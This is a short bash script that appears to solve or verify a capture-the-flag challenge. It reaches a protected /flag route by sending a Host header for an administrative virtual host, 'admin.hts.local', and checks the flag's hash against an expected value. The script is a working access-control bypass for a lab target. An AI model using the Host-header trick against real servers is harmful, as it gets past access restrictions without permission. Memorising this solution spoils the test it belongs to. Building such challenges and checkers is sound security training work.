#!/usr/bin/env bash
set -euo pipefail

BASE_URL="http://${TARGET_HOST}:${TARGET_PORT}"

# Step 1: the default vhost refuses the protected route
curl -sS "${BASE_URL}/flag" >/dev/null

# Step 2: request the same route on the discovered administrative vhost
FLAG=$(curl -sS -H "Host: admin.hts.local" "${BASE_URL}/flag" \
  | python3 -c "import json,sys; print(json.load(sys.stdin)['flag'].strip())")

ACTUAL_HASH=$(printf '%s' "${FLAG}" | sha256sum | awk '{print $1}')
if [[ "${ACTUAL_HASH}" != "${EXPECTED_FLAG_SHA256}" ]]; then
  echo "Flag hash mismatch" >&2
  exit 1
fi
